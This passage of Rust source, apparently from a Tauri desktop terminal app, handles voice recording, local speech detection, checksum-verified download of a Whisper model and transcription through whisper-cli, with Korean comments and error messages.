use crate::platform;
use cpal::traits::{DeviceTrait, HostTrait, StreamTrait};
use cpal::{SampleFormat, StreamConfig};
use serde::Serialize;
use sha1::{Digest, Sha1};
use std::path::{Path, PathBuf};
use std::sync::{Arc, Mutex, OnceLock};
use tauri::Emitter;
use tokio::io::AsyncWriteExt;
use tokio::process::Command as TokioCommand;
use tokio::time::Duration;

#[derive(Debug, Default, Clone)]
struct VoiceState {
    recording: bool,
    started_ms: u64,
    stopping: bool,
    session_id: u64,
}

static VOICE_STATE: OnceLock<Mutex<VoiceState>> = OnceLock::new();

/// CPAL의 macOS Stream은 Send가 아니다. 별도 스레드가 Stream을 소유하고,
/// Tauri 명령은 안전한 채널로 시작/종료만 요청한다.
struct CapturedVoiceSamples {
    samples: Vec<f32>,
    truncated: bool,
}

/// 캡처 콜백 전용 버퍼. 잠금 경합 시 콜백을 기다리지 않고 해당 블록만 버린다.
/// stop은 stream drop 이후에만 버퍼를 회수하므로 정상 흐름에서 경합은 없다.
struct NativeSampleBuffer {
    samples: Vec<f32>,
    phase: f64,
    truncated: bool,
    speech_detected: bool,
    silent_input_frames: u64,
    auto_stop: bool,
}

struct NativeVoiceCaptureController {
    stop_tx: std::sync::mpsc::Sender<std::sync::mpsc::Sender<Result<CapturedVoiceSamples, String>>>,
}

static NATIVE_VOICE_CAPTURE: OnceLock<Mutex<Option<NativeVoiceCaptureController>>> =
    OnceLock::new();
/// 첫 사용 모델 다운로드가 겹쳐 손상된 파일을 만들지 않도록 단일 작업으로 직렬화한다.
static NATIVE_MODEL_DOWNLOAD: OnceLock<tokio::sync::Mutex<()>> = OnceLock::new();

fn native_voice_capture_lock() -> &'static Mutex<Option<NativeVoiceCaptureController>> {
    NATIVE_VOICE_CAPTURE.get_or_init(|| Mutex::new(None))
}

fn native_model_download_lock() -> &'static tokio::sync::Mutex<()> {
    NATIVE_MODEL_DOWNLOAD.get_or_init(|| tokio::sync::Mutex::new(()))
}

fn voice_state_lock() -> &'static Mutex<VoiceState> {
    VOICE_STATE.get_or_init(|| Mutex::new(VoiceState::default()))
}

fn set_voice_state(recording: bool, started_ms: u64) -> Result<(), String> {
    let mut state = voice_state_lock()
        .lock()
        .map_err(|_| voice_error("STATE_LOCK_POISONED", "voice state lock poisoned"))?;
    state.recording = recording;
    state.started_ms = started_ms;
    state.stopping = false;
    Ok(())
}

fn finish_stop(recording: bool, started_ms: u64) -> Result<(), String> {
    let mut state = voice_state_lock()
        .lock()
        .map_err(|_| voice_error("STATE_LOCK_POISONED", "voice state lock poisoned"))?;
    state.recording = recording;
    state.started_ms = started_ms;
    state.stopping = false;
    Ok(())
}

fn mark_recording_started() -> Result<u64, String> {
    let mut state = voice_state_lock()
        .lock()
        .map_err(|_| voice_error("STATE_LOCK_POISONED", "voice state lock poisoned"))?;
    if state.stopping {
        return Err(voice_error(
            "TRANSITION_IN_PROGRESS",
            "이전 음성 녹음 종료 처리 중입니다. 잠시 후 다시 시도하세요.",
        ));
    }
    if state.recording {
        return Err(voice_error(
            "ALREADY_RECORDING",
            "이미 음성 녹음이 진행 중입니다.",
        ));
    }
    let started_ms = now_ms();
    state.session_id = state.session_id.saturating_add(1);
    state.recording = true;
    state.started_ms = started_ms;
    Ok(started_ms)
}

fn mark_recording_stopped() -> Result<u64, String> {
    let mut state = voice_state_lock()
        .lock()
        .map_err(|_| voice_error("STATE_LOCK_POISONED", "voice state lock poisoned"))?;
    if state.stopping {
        return Err(voice_error(
            "TRANSITION_IN_PROGRESS",
            "이전 음성 녹음 종료 처리 중입니다. 잠시 후 다시 시도하세요.",
        ));
    }
    if !state.recording {
        return Err(voice_error(
            "NOT_RECORDING",
            "현재 진행 중인 음성 녹음이 없습니다.",
        ));
    }
    let started_ms = state.started_ms;
    state.recording = false;
    state.started_ms = 0;
    state.stopping = true;
    Ok(started_ms)
}

fn now_ms() -> u64 {
    std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_millis() as u64)
        .unwrap_or(0)
}

fn voice_state_snapshot() -> Result<VoiceState, String> {
    voice_state_lock()
        .lock()
        .map(|state| state.clone())
        .map_err(|_| voice_error("STATE_LOCK_POISONED", "voice state lock poisoned"))
}

const VOICE_ERR_PREFIX: &str = "LUM_VOICE_ERROR";

fn voice_error(code: &str, message: impl AsRef<str>) -> String {
    format!("{VOICE_ERR_PREFIX}::{code}::{}", message.as_ref())
}

const DEFAULT_VOICE_START_CMD_TIMEOUT_MS: u64 = 8_000;
const DEFAULT_VOICE_STOP_CMD_TIMEOUT_MS: u64 = 12_000;
const DEFAULT_VOICE_TRANSCRIPT_WAIT_MS: u64 = 2_000;
const TRANSCRIPT_STALE_TOLERANCE_MS: u64 = 1_000;

fn parse_voice_timeout_ms(env_key: &str, default_ms: u64) -> u64 {
    std::env::var(env_key)
        .ok()
        .and_then(|raw| raw.trim().parse::<u64>().ok())
        .filter(|value| *value > 0)
        .unwrap_or(default_ms)
}

fn voice_transcript_wait_ms() -> u64 {
    parse_voice_timeout_ms(
        "LUM_VOICE_TRANSCRIPT_WAIT_MS",
        DEFAULT_VOICE_TRANSCRIPT_WAIT_MS,
    )
}

fn transcript_file_path() -> PathBuf {
    platform::home_dir()
        .join(".lum_whisper")
        .join("last_transcript.txt")
}

fn voice_recordings_dir() -> PathBuf {
    platform::home_dir().join(".lum_whisper").join("recordings")
}

fn default_whisper_model_path() -> PathBuf {
    platform::home_dir()
        .join(".lum_whisper")
        .join("models")
        .join("ggml-base.bin")
}

fn default_whisper_cli_path() -> PathBuf {
    let name = if cfg!(windows) {
        "whisper-cli.exe"
    } else {
        "whisper-cli"
    };
    let local_path = platform::home_dir().join(".lum_whisper").join(name);
    if local_path.is_file() {
        return local_path;
    }

    // Homebrew·시스템 패키지 설치 경로도 별도 환경변수 없이 사용할 수 있게 한다.
    if let Some(path_var) = std::env::var_os("PATH") {
        for directory in std::env::split_paths(&path_var) {
            let candidate = directory.join(name);
            if candidate.is_file() {
                return candidate;
            }
        }
    }

    // 설치되지 않은 경우 기존 오류 메시지가 안내하는 사용자 경로를 유지한다.
    local_path
}

const WHISPER_SAMPLE_RATE: u32 = 16_000;
const DEFAULT_WHISPER_LANGUAGE: &str = "ko";
const DEFAULT_NATIVE_MAX_SECONDS: u32 = 10 * 60;
const MAX_NATIVE_SECONDS: u32 = 30 * 60;
const DEFAULT_VAD_SILENCE_MS: u64 = 800;
const DEFAULT_VAD_THRESHOLD: f32 = 0.015;
const DEFAULT_WHISPER_MODEL_DOWNLOAD_URL: &str =
    "https://huggingface.co/ggerganov/whisper.cpp/resolve/main/ggml-base.bin";
// whisper.cpp models/README.md의 ggml-base.bin 공개 SHA-1.
const DEFAULT_WHISPER_MODEL_SHA1: &str = "465707469ff3a37a2b9b8d8f89f2f99de7299dac";
/// Whisper 모델 다운로드 상한 — 악성/오설정 서버의 디스크 고갈 방지(최대 large-v3급 포함 여유).
const MAX_WHISPER_MODEL_BYTES: u64 = 4 * 1024 * 1024 * 1024;
const MAX_WHISPER_DOWNLOAD_REDIRECTS: usize = 5;
const WHISPER_DOWNLOAD_CONNECT_TIMEOUT: Duration = Duration::from_secs(15);
const WHISPER_DOWNLOAD_READ_TIMEOUT: Duration = Duration::from_secs(30);
/// 음성 전사/미리보기 파일 읽기 상한 — 무한 폴링 읽기 중 대용량 파일 OOM 방지.
const MAX_VOICE_TRANSCRIPT_BYTES: u64 = 1024 * 1024;
/// 보이스 훅/Whisper 서브프로세스 stdout·stderr 각각의 상한.
const MAX_VOICE_COMMAND_OUTPUT_BYTES: usize = 1024 * 1024;

fn read_voice_transcript_text(path: &Path) -> Option<String> {
    crate::fs_atomic::read_text_limited(path, MAX_VOICE_TRANSCRIPT_BYTES).ok()
}

fn whisper_language() -> String {
    std::env::var("LUM_WHISPER_LANGUAGE")
        .ok()
        .map(|raw| raw.trim().to_ascii_lowercase())
        .filter(|value| {
            !value.is_empty()
                && value.len() <= 16
                && value
                    .chars()
                    .all(|ch| ch.is_ascii_alphanumeric() || ch == '-' || ch == '_')
        })
        .unwrap_or_else(|| DEFAULT_WHISPER_LANGUAGE.to_string())
}

#[derive(Clone, Serialize)]
#[serde(rename_all = "camelCase")]
struct VoiceModelDownloadProgress {
    downloaded_bytes: u64,
    total_bytes: Option<u64>,
}

fn native_model_auto_download_enabled() -> bool {
    !matches!(
        std::env::var("LUM_WHISPER_AUTO_DOWNLOAD").as_deref(),
        Ok("0") | Ok("false") | Ok("FALSE") | Ok("off") | Ok("OFF")
    )
}

fn native_model_download_url() -> String {
    std::env::var("LUM_WHISPER_MODEL_DOWNLOAD_URL")
        .ok()
        .filter(|url| url.starts_with("https://"))
        .unwrap_or_else(|| DEFAULT_WHISPER_MODEL_DOWNLOAD_URL.to_string())
}

fn native_model_expected_sha1(url: &str) -> Option<&'static str> {
    (url == DEFAULT_WHISPER_MODEL_DOWNLOAD_URL).then_some(DEFAULT_WHISPER_MODEL_SHA1)
}

fn native_model_download_temp_path(model: &Path) -> PathBuf {
    model.with_extension(format!("bin.part-{}-{}", std::process::id(), now_ms()))
}

/// 누적 바이트 + 다음 청크가 상한을 넘지 않는지(오버플로 포화 포함).
fn whisper_model_size_allowed(downloaded: u64, incoming: usize, limit: u64) -> bool {
    downloaded.saturating_add(incoming as u64) <= limit
}

fn whisper_download_client() -> Result<reqwest::Client, String> {
    // 기본 reqwest 정책은 https→http 다운그레이드/메타데이터 리다이렉트도 추적한다.
    reqwest::Client::builder()
        .connect_timeout(WHISPER_DOWNLOAD_CONNECT_TIMEOUT)
        .read_timeout(WHISPER_DOWNLOAD_READ_TIMEOUT)
        .redirect(crate::http_client::https_redirect_policy(
            MAX_WHISPER_DOWNLOAD_REDIRECTS,
        ))
        .user_agent("LUM-Terminal")
        .build()
        .map_err(|e| {
            voice_error(
                "MODEL_DOWNLOAD_CLIENT_FAILED",
                format!("다운로드 클라이언트 생성 실패: {e}"),
            )
        })
}

async fn ensure_native_whisper_model(app: Option<&tauri::AppHandle>) -> Result<(), String> {
    // 사용자가 명시한 경로는 임의 URL로 보완하지 않는다. 의도치 않은 대용량 다운로드를 막는다.
    if let Ok(raw_model) = std::env::var("LUM_WHISPER_MODEL") {
        let model = PathBuf::from(raw_model);
        return model.is_file().then_some(()).ok_or_else(|| {
            voice_error(
                "WHISPER_MODEL_NOT_FOUND",
                format!("설정한 Whisper 모델을 찾지 못했습니다: {}", model.display()),
            )
        });
    }

    let model = default_whisper_model_path();
    if model.is_file() {
        return Ok(());
    }
    if !native_model_auto_download_enabled() {
        return Err(voice_error(
            "WHISPER_MODEL_NOT_FOUND",
            "Whisper 기본 모델이 없고 자동 다운로드가 꺼져 있습니다. ggml-base.bin을 배치하거나 LUM_WHISPER_AUTO_DOWNLOAD=1로 설정하세요.",
        ));
    }
    if std::env::var("LUM_WHISPER_CPP_CMD").is_err() && !default_whisper_cli_path().is_file() {
        return Err(voice_error(
            "WHISPER_CLI_NOT_FOUND",
            format!(
                "whisper-cli를 찾지 못했습니다: {}. 모델 다운로드 전에 whisper.cpp를 설치하세요.",
                default_whisper_cli_path().display()
            ),
        ));
    }

    let _download_guard = native_model_download_lock().lock().await;
    // 대기 중 다른 요청이 다운로드를 끝냈을 수 있다.
    if model.is_file() {
        return Ok(());
    }
    let parent = model.parent().ok_or_else(|| {
        voice_error(
            "MODEL_DIR_INVALID",
            "Whisper 모델 저장 경로의 상위 폴더를 찾지 못했습니다.",
        )
    })?;
    // ~/.lum_whisper 와 models 하위 폴더 모두 Unix 0700으로 제한.
    crate::fs_atomic::ensure_private_dir(&voice_hook_base_dir()).map_err(|e| {
        voice_error(
            "MODEL_DIR_CREATE_FAILED",
            format!("Whisper 모델 폴더 생성 실패: {e}"),
        )
    })?;
    crate::fs_atomic::ensure_private_dir(parent).map_err(|e| {
        voice_error(
            "MODEL_DIR_CREATE_FAILED",
            format!("Whisper 모델 폴더 생성 실패: {e}"),
        )
    })?;

    let url = native_model_download_url();
    let response = whisper_download_client()?
        .get(&url)
        .send()
        .await
        .map_err(|e| {
            voice_error(
                "MODEL_DOWNLOAD_FAILED",
                format!("Whisper 모델 다운로드 연결 실패: {e}"),
            )
        })?
        .error_for_status()
        .map_err(|e| {
            voice_error(
                "MODEL_DOWNLOAD_FAILED",
                format!("Whisper 모델 다운로드 응답 오류: {e}"),
            )
        })?;
    let total_bytes = response.content_length();
    if total_bytes == Some(0) {
        return Err(voice_error(
            "MODEL_DOWNLOAD_FAILED",
            "Whisper 모델 다운로드가 비어 있습니다.",
        ));
    }
    if total_bytes.is_some_and(|len| len > MAX_WHISPER_MODEL_BYTES) {
        return Err(voice_error(
            "MODEL_DOWNLOAD_TOO_LARGE",
            format!(
                "Whisper 모델이 너무 큽니다 (상한 {} bytes).",
                MAX_WHISPER_MODEL_BYTES
            ),
        ));
    }

    let temp = native_model_download_temp_path(&model);
    let mut options = tokio::fs::OpenOptions::new();
    options.write(true).create_new(true);
    #[cfg(unix)]
    {
        // 모델 임시 파일은 생성 시점부터 소유자 전용 0600.
        options.mode(0o600);
    }
    let mut output = options.open(&temp).await.map_err(|e| {
        voice_error(
            "MODEL_DOWNLOAD_WRITE_FAILED",
            format!("임시 모델 파일 생성 실패: {e}"),
        )
    })?;
    let mut downloaded_bytes = 0_u64;
    let mut hasher = Sha1::new();
    let mut stream = response.bytes_stream();
    let download_result = async {
        use futures_util::StreamExt;
        while let Some(chunk) = stream.next().await {
            let chunk = chunk.map_err(|e| {
                voice_error(
                    "MODEL_DOWNLOAD_FAILED",
                    format!("Whisper 모델 다운로드 중단: {e}"),
                )
            })?;
            if !whisper_model_size_allowed(downloaded_bytes, chunk.len(), MAX_WHISPER_MODEL_BYTES) {
                return Err(voice_error(
                    "MODEL_DOWNLOAD_TOO_LARGE",
                    format!(
                        "Whisper 모델이 너무 큽니다 (상한 {} bytes).",
                        MAX_WHISPER_MODEL_BYTES
                    ),
                ));
            }
            output.write_all(&chunk).await.map_err(|e| {
                voice_error(
                    "MODEL_DOWNLOAD_WRITE_FAILED",
                    format!("모델 파일 쓰기 실패: {e}"),
                )
            })?;
            hasher.update(&chunk);
            downloaded_bytes = downloaded_bytes.saturating_add(chunk.len() as u64);
            if let Some(app) = app {
                let _ = app.emit(
                    "voice_model_download_progress",
                    VoiceModelDownloadProgress {
                        downloaded_bytes,
                        total_bytes,
                    },
                );
            }
        }
        output.flush().await.map_err(|e| {
            voice_error(
                "MODEL_DOWNLOAD_WRITE_FAILED",
                format!("모델 파일 저장 실패: {e}"),
            )
        })?;
        output.sync_all().await.map_err(|e| {
            voice_error(
                "MODEL_DOWNLOAD_WRITE_FAILED",
                format!("모델 파일 동기화 실패: {e}"),
            )
        })?;
        if downloaded_bytes == 0 {
            return Err(voice_error(
                "MODEL_DOWNLOAD_FAILED",
                "Whisper 모델 다운로드가 비어 있습니다.",
            ));
        }
        if let Some(total) = total_bytes.filter(|total| *total > 0) {
            if downloaded_bytes != total {
                return Err(voice_error(
                    "MODEL_DOWNLOAD_INCOMPLETE",
                    format!(
                        "Whisper 모델 다운로드가 불완전합니다 ({downloaded_bytes}/{total} bytes)."
                    ),
                ));
            }
        }
        if let Some(expected_sha1) = native_model_expected_sha1(&url) {
            let actual_sha1 = format!("{:x}", hasher.finalize());
            if actual_sha1 != expected_sha1 {
                return Err(voice_error(
                    "MODEL_DOWNLOAD_CHECKSUM_FAILED",
                    "Whisper 모델 무결성 검증에 실패했습니다.",
                ));
            }
        }
        Ok(())
    }
    .await;
    if let Err(err) = download_result {
        let _ = tokio::fs::remove_file(&temp).await;
        return Err(err);
    }
    if let Err(e) = tokio::fs::rename(&temp, &model).await {
        let _ = tokio::fs::remove_file(&temp).await;
        return Err(voice_error(
            "MODEL_DOWNLOAD_FINALIZE_FAILED",
            format!("Whisper 모델 저장 완료 처리 실패: {e}"),
        ));
    }
    Ok(())
}

fn native_max_samples() -> usize {
    let seconds = std::env::var("LUM_VOICE_NATIVE_MAX_SECONDS")
        .ok()
        .and_then(|raw| raw.trim().parse::<u32>().ok())
        .filter(|seconds| *seconds > 0)
        .unwrap_or(DEFAULT_NATIVE_MAX_SECONDS)
        .min(MAX_NATIVE_SECONDS);
    WHISPER_SAMPLE_RATE
        .saturating_mul(seconds)
        .try_into()
        .unwrap_or(usize::MAX)
}

fn native_vad_silence_ms() -> u64 {
    parse_voice_timeout_ms("LUM_VOICE_VAD_SILENCE_MS", DEFAULT_VAD_SILENCE_MS)
}

fn native_vad_threshold() -> f32 {
    std::env::var("LUM_VOICE_VAD_THRESHOLD")
        .ok()
        .and_then(|raw| raw.trim().parse::<f32>().ok())
        .filter(|value| value.is_finite() && *value > 0.0 && *value <= 1.0)
        .unwrap_or(DEFAULT_VAD_THRESHOLD)
}

fn update_native_vad(
    buffer: &mut NativeSampleBuffer,
    rms: f32,
    input_frames: usize,
    input_sample_rate: u32,
) {
    if buffer.auto_stop || input_frames == 0 {
        return;
    }
    if rms >= native_vad_threshold() {
        buffer.speech_detected = true;
        buffer.silent_input_frames = 0;
        return;
    }
    if !buffer.speech_detected {
        return;
    }
    buffer.silent_input_frames = buffer
        .silent_input_frames
        .saturating_add(input_frames as u64);
    let required_frames =
        (input_sample_rate as u64).saturating_mul(native_vad_silence_ms()) / 1_000;
    if buffer.silent_input_frames >= required_frames.max(1) {
        buffer.auto_stop = true;
    }
}

fn append_native_samples<T: Copy>(
    target: &Arc<Mutex<NativeSampleBuffer>>,
    data: &[T],
    channels: usize,
    input_sample_rate: u32,
    cap: usize,
    to_f32: impl Fn(T) -> f32,
) {
    if channels == 0 {
        return;
    }
    // 오디오 스레드는 lock을 기다리면 안 된다. stop 시의 짧은 경합은 다음 block으로 회복된다.
    let Ok(mut buffer) = target.try_lock() else {
        return;
    };
    if buffer.samples.len() >= cap {
        buffer.truncated = true;
        return;
    }
    for frame in data.chunks(channels) {
        let mut sum = 0.0_f32;
        let mut square_sum = 0.0_f32;
        for sample in frame.iter().copied() {
            let sample = to_f32(sample);
            sum += sample;
            square_sum += sample * sample;
        }
        let mixed = sum / frame.len() as f32;
        let rms = (square_sum / frame.len() as f32).sqrt();
        update_native_vad(&mut buffer, rms, 1, input_sample_rate);
        // Whisper 입력은 16kHz다. 위상 누적으로 장치 기본 44.1/48kHz를 결정적으로 다운샘플한다.
        buffer.phase += WHISPER_SAMPLE_RATE as f64 / input_sample_rate as f64;
        while buffer.phase >= 1.0 {
            if buffer.samples.len() >= cap {
                buffer.truncated = true;
                return;
            }
            buffer.samples.push(mixed.clamp(-1.0, 1.0));
            buffer.phase -= 1.0;
        }
    }
}

fn create_native_input_stream() -> Result<(cpal::Stream, Arc<Mutex<NativeSampleBuffer>>), String> {
    let host = cpal::default_host();
    let device = host.default_input_device().ok_or_else(|| {
        voice_error(
            "INPUT_DEVICE_UNAVAILABLE",
            "사용 가능한 기본 마이크를 찾지 못했습니다.",
        )
    })?;
    let supported = device.default_input_config().map_err(|e| {
        voice_error(
            "INPUT_CONFIG_UNAVAILABLE",
            format!("마이크 설정을 읽지 못했습니다: {e}"),
        )
    })?;
    let sample_format = supported.sample_format();
    let config: StreamConfig = supported.into();
    let channels = config.channels as usize;
    let input_sample_rate = config.sample_rate.0;
    let samples = Arc::new(Mutex::new(NativeSampleBuffer {
        // 콜백 중 재할당을 막기 위해 허용 녹음 시간만큼 시작 시 확보한다.
        samples: Vec::with_capacity(native_max_samples()),
        phase: 0.0,
        truncated: false,
        speech_detected: false,
        silent_input_frames: 0,
        auto_stop: false,
    }));
    let cap = native_max_samples();
    let err_fn = |err| eprintln!("LUM native voice input stream error: {err}");

    let stream = match sample_format {
        SampleFormat::F32 => {
            let target = Arc::clone(&samples);
            device.build_input_stream(
                &config,
                move |data: &[f32], _| {
                    append_native_samples(&target, data, channels, input_sample_rate, cap, |v| v);
                },
                err_fn,
                None,
            )
        }
        SampleFormat::I16 => {
            let target = Arc::clone(&samples);
            device.build_input_stream(
                &config,
                move |data: &[i16], _| {
                    append_native_samples(&target, data, channels, input_sample_rate, cap, |v| {
                        v as f32 / i16::MAX as f32
                    });
                },
                err_fn,
                None,
            )
        }
        SampleFormat::U16 => {
            let target = Arc::clone(&samples);
            device.build_input_stream(
                &config,
                move |data: &[u16], _| {
                    append_native_samples(&target, data, channels, input_sample_rate, cap, |v| {
                        (v as f32 - 32768.0) / 32768.0
                    });
                },
                err_fn,
                None,
            )
        }
        format => {
            return Err(voice_error(
                "INPUT_FORMAT_UNSUPPORTED",
                format!("지원하지 않는 마이크 샘플 형식입니다: {format:?}"),
            ))
        }
    }
    .map_err(|e| {
        voice_error(
            "INPUT_STREAM_CREATE_FAILED",
            format!("마이크 스트림을 열지 못했습니다: {e}"),
        )
    })?;

    Ok((stream, samples))
}

fn recover_native_samples(
    mut samples: Arc<Mutex<NativeSampleBuffer>>,
) -> Result<CapturedVoiceSamples, String> {
    // CoreAudio callback이 stream drop 직후 한 번 더 반환 중일 수 있다.
    // 콜백과 경쟁하지 않는 worker에서만 짧게 기다린 뒤 버퍼 소유권을 회수한다.
    for _ in 0..20 {
        match Arc::try_unwrap(samples) {
            Ok(buffer) => {
                let buffer = buffer.into_inner().map_err(|_| {
                    voice_error("STATE_LOCK_POISONED", "native voice samples lock poisoned")
                })?;
                return Ok(CapturedVoiceSamples {
                    samples: buffer.samples,
                    truncated: buffer.truncated,
                });
            }
            Err(shared) => {
                samples = shared;
                std::thread::sleep(Duration::from_millis(5));
            }
        }
    }
    Err(voice_error(
        "INPUT_BUFFER_BUSY",
        "마이크 버퍼가 종료 시간 안에 해제되지 않았습니다.",
    ))
}

fn native_vad_stop_requested(samples: &Arc<Mutex<NativeSampleBuffer>>) -> bool {
    let detected = samples
        .try_lock()
        .map(|buffer| buffer.auto_stop)
        .unwrap_or(false);
    // 사용자가 수동 중지를 먼저 시작했다면 VAD는 캡처 스레드에 개입하지 않는다.
    // 수동 경로가 stream 회수와 전사 결과 반환을 일관되게 소유한다.
    detected
        && voice_state_snapshot()
            .map(|state| state.recording && !state.stopping)
            .unwrap_or(false)
}

fn clear_native_voice_capture() {
    if let Ok(mut slot) = native_voice_capture_lock().lock() {
        let _ = slot.take();
    }
}

fn emit_native_auto_transcript(
    app: tauri::AppHandle,
    session_id: u64,
    capture: Result<CapturedVoiceSamples, String>,
) {
    tauri::async_runtime::spawn(async move {
        let result = match capture {
            Ok(capture) => match write_native_wav(capture) {
                Ok(wav) => transcribe_native_wav(&wav).await,
                Err(err) => Err(err),
            },
            Err(err) => Err(err),
        };
        // 자동 종료 뒤 새 녹음이 시작됐다면 이전 세션의 결과를 입력창에 섞지 않는다.
        let current_session = voice_state_snapshot()
            .map(|state| state.session_id == session_id && !state.recording)
            .unwrap_or(false);
        if !current_session {
            return;
        }
        match result {
            Ok(text) => {
                let _ = app.emit("voice_transcript", text);
            }
            Err(err) => {
                let _ = app.emit("voice_recording_error", err);
            }
        }
    });
}

fn start_native_voice_capture(
    app: Option<tauri::AppHandle>,
    session_id: u64,
) -> Result<(), String> {
    let (ready_tx, ready_rx) = std::sync::mpsc::sync_channel(1);
    let (stop_tx, stop_rx) =
        std::sync::mpsc::channel::<std::sync::mpsc::Sender<Result<CapturedVoiceSamples, String>>>();
    std::thread::Builder::new()
        .name("lum-native-voice".into())
        .spawn(move || {
            let (stream, samples) = match create_native_input_stream() {
                Ok(capture) => capture,
                Err(err) => {
                    let _ = ready_tx.send(Err(err));
                    return;
                }
            };
            if let Err(err) = stream.play() {
                let _ = ready_tx.send(Err(voice_error(
                    "INPUT_STREAM_START_FAILED",
                    format!("마이크를 시작하지 못했습니다: {err}"),
                )));
                return;
            }
            let _ = ready_tx.send(Ok(()));
            loop {
                match stop_rx.recv_timeout(Duration::from_millis(50)) {
                    Ok(reply_tx) => {
                        // stream은 이 스레드에서 drop되어 CoreAudio 캡처가 즉시 멈춘다.
                        drop(stream);
                        let captured = recover_native_samples(samples);
                        let _ = reply_tx.send(captured);
                        return;
                    }
                    Err(std::sync::mpsc::RecvTimeoutError::Timeout)
                        if native_vad_stop_requested(&samples) =>
                    {
                        drop(stream);
                        let captured = recover_native_samples(samples);
                        let _ = finish_stop(false, 0);
                        clear_native_voice_capture();
                        if let Some(app) = app {
                            let _ = app.emit("voice_recording_state", false);
                            emit_native_auto_transcript(app, session_id, captured);
                        }
                        return;
                    }
                    Err(std::sync::mpsc::RecvTimeoutError::Timeout) => {}
                    Err(std::sync::mpsc::RecvTimeoutError::Disconnected) => return,
                }
            }
        })
        .map_err(|e| {
            voice_error(
                "INPUT_THREAD_CREATE_FAILED",
                format!("마이크 스레드를 시작하지 못했습니다: {e}"),
            )
        })?;

    ready_rx
        .recv_timeout(Duration::from_secs(5))
        .map_err(|_| voice_error("INPUT_START_TIMEOUT", "마이크 시작 시간이 초과되었습니다."))??;
    let mut slot = native_voice_capture_lock()
        .lock()
        .map_err(|_| voice_error("STATE_LOCK_POISONED", "native voice capture lock poisoned"))?;
    *slot = Some(NativeVoiceCaptureController { stop_tx });
    Ok(())
}

fn take_native_voice_capture() -> Result<Option<CapturedVoiceSamples>, String> {
    let controller = native_voice_capture_lock()
        .lock()
        .map_err(|_| voice_error("STATE_LOCK_POISONED", "native voice capture lock poisoned"))
        .map(|mut slot| slot.take())?;
    let Some(controller) = controller else {
        return Ok(None);
    };
    let (reply_tx, reply_rx) = std::sync::mpsc::channel();
    controller.stop_tx.send(reply_tx).map_err(|_| {
        voice_error(
            "INPUT_THREAD_STOP_FAILED",
            "마이크 캡처 스레드가 이미 종료되었습니다.",
        )
    })?;
    reply_rx
        .recv_timeout(Duration::from_secs(3))
        .map_err(|_| {
            voice_error(
                "INPUT_STOP_TIMEOUT",
                "마이크 캡처 종료 시간이 초과되었습니다.",
            )
        })?
        .map(Some)
}

fn write_native_wav(capture: CapturedVoiceSamples) -> Result<PathBuf, String> {
    let CapturedVoiceSamples { samples, truncated } = capture;
    if samples.is_empty() {
        return Err(voice_error(
            "NO_AUDIO_CAPTURED",
            "마이크에서 음성을 받지 못했습니다. 권한과 입력 장치를 확인하세요.",
        ));
    }
    crate::fs_atomic::ensure_private_dir(&voice_hook_base_dir()).map_err(|e| {
        voice_error(
            "RECORDING_DIR_CREATE_FAILED",
            format!("음성 녹음 폴더 생성 실패: {e}"),
        )
    })?;
    let dir = voice_recordings_dir();
    crate::fs_atomic::ensure_private_dir(&dir).map_err(|e| {
        voice_error(
            "RECORDING_DIR_CREATE_FAILED",
            format!("음성 녹음 폴더 생성 실패: {e}"),
        )
    })?;
    let path = dir.join(format!("voice-{}.wav", now_ms()));
    let spec = hound::WavSpec {
        channels: 1,
        sample_rate: WHISPER_SAMPLE_RATE,
        bits_per_sample: 16,
        sample_format: hound::SampleFormat::Int,
    };
    let mut options = std::fs::OpenOptions::new();
    options.write(true).create(true).truncate(true);
    #[cfg(unix)]
    {
        use std::os::unix::fs::OpenOptionsExt;
        // 녹음 WAV는 생성 시점부터 소유자 전용 0600.
        options.mode(0o600);
    }
    let file = options
        .open(&path)
        .map_err(|e| voice_error("WAV_WRITE_FAILED", format!("음성 WAV 파일 생성 실패: {e}")))?;
    let mut writer = hound::WavWriter::new(file, spec)
        .map_err(|e| voice_error("WAV_WRITE_FAILED", format!("음성 WAV 파일 생성 실패: {e}")))?;
    for sample in samples {
        writer
            .write_sample((sample.clamp(-1.0, 1.0) * i16::MAX as f32) as i16)
            .map_err(|e| voice_error("WAV_WRITE_FAILED", format!("음성 WAV 쓰기 실패: {e}")))?;
    }
    writer
        .finalize()
        .map_err(|e| voice_error("WAV_WRITE_FAILED", format!("음성 WAV 마무리 실패: {e}")))?;
    if truncated {
        // 전체 파일은 남겨 전사할 수 있지만 사용자가 결과가 잘렸음을 알 수 있게 한다.
        eprintln!("LUM native voice recording reached configured sample limit");
    }
    Ok(path)
}

async fn transcribe_native_wav(wav: &Path) -> Result<String, String> {
    // 모델/CLI 검증 실패도 포함해 녹음 원본은 항상 정리한다.
    let result = transcribe_native_wav_inner(wav).await;
    let _ = std::fs::remove_file(wav);
    result
}

async fn transcribe_native_wav_inner(wav: &Path) -> Result<String, String> {
    let model = std::env::var("LUM_WHISPER_MODEL")
        .map(PathBuf::from)
        .unwrap_or_else(|_| default_whisper_model_path());
    if !model.is_file() {
        return Err(voice_error("WHISPER_MODEL_NOT_FOUND", format!("Whisper 모델을 찾지 못했습니다: {}. ggml-base.bin을 배치하거나 LUM_WHISPER_MODEL을 설정하세요.", model.display())));
    }
    let output_base = wav.with_extension("");
    let output_txt = output_base.with_extension("txt");
    let cli = default_whisper_cli_path();
    let output = if let Ok(template) = std::env::var("LUM_WHISPER_CPP_CMD") {
        if !template.contains("{audio}") || !template.contains("{model}") {
            return Err(voice_error(
                "WHISPER_COMMAND_INVALID",
                "LUM_WHISPER_CPP_CMD에는 {audio}와 {model} 자리표시자가 모두 필요합니다.",
            ));
        }
        run_shell_capture(
            &template
                .replace("{audio}", &wav.display().to_string())
                .replace("{model}", &model.display().to_string()),
            parse_voice_timeout_ms("LUM_WHISPER_CPP_TIMEOUT_MS", 90_000),
        )
        .await?
    } else {
        if !cli.is_file() {
            return Err(voice_error("WHISPER_CLI_NOT_FOUND", format!("whisper-cli를 찾지 못했습니다: {}. 설치하거나 LUM_WHISPER_CPP_CMD를 설정하세요.", cli.display())));
        }
        let model_arg = model.to_string_lossy().into_owned();
        let audio_arg = wav.to_string_lossy().into_owned();
        let output_arg = output_base.to_string_lossy().into_owned();
        let language = whisper_language();
        let whisper_timeout_ms = parse_voice_timeout_ms("LUM_WHISPER_CPP_TIMEOUT_MS", 90_000);
        let mut command = TokioCommand::new(&cli);
        command.args([
            "-m",
            model_arg.as_str(),
            "-f",
            audio_arg.as_str(),
            "-l",
            language.as_str(),
